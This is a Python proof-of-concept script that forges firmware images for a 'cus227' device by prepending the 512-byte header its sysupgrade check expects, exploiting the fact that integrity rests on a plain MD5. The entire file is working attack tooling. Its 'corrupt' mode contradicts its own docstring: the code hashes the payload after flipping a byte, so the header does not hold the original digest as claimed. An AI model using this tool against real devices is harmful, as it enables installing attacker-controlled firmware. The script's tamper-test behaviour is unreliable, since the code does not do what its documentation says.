#!/usr/bin/env python3
"""make_poc_image.py wrap|corrupt <payload> <out>   (standard library only)

Wraps any payload in the 512-byte header of the cus227 image format that sbin/sysupgrade checks
(lib/upgrade/platform.sh:255-267, board "cus227"):

    bytes   0..15   raw (binary) MD5 of bytes 512..end -- the check prints these 16 bytes with hexdump as 32 hex
                    digits and compares them with the md5sum of the rest (the "expected" digest ships in the image)
    bytes  16..511  never read by the check
    bytes 512..     payload; its first two bytes must equal the first two bytes of the flash "firmware"
                    partition -- on a shipped device that is "hs" (0x68 0x73, SquashFS magic)

wrap     : <payload> + header with the matching MD5
corrupt  : <payload> with one byte flipped at 0x100000, header still carries the MD5 of the unflipped payload
           (the only kind of tampering the device-side check can notice)
No secret, key or vendor tool is involved: MD5 is all an attacker needs.
"""
import hashlib
import sys


def main():
    mode, payload_path, out_path = sys.argv[1:4]
    payload = open(payload_path, "rb").read()
    digest = hashlib.md5(payload).hexdigest()
    if mode == "corrupt":
        i = 0x100000
        payload = payload[:i] + bytes([payload[i] ^ 0x01]) + payload[i + 1:]
    elif mode != "wrap":
        sys.exit(__doc__)
    with open(out_path, "wb") as f:
        f.write(hashlib.md5(payload).digest() + bytes(496) + payload)   # 16 + 496 = 512
    print("%s: %s -> %s (%d bytes, header md5 %s, payload magic %r)" % (
        mode, payload_path, out_path, 512 + len(payload), digest, payload[:2]))


if __name__ == "__main__":
    main()
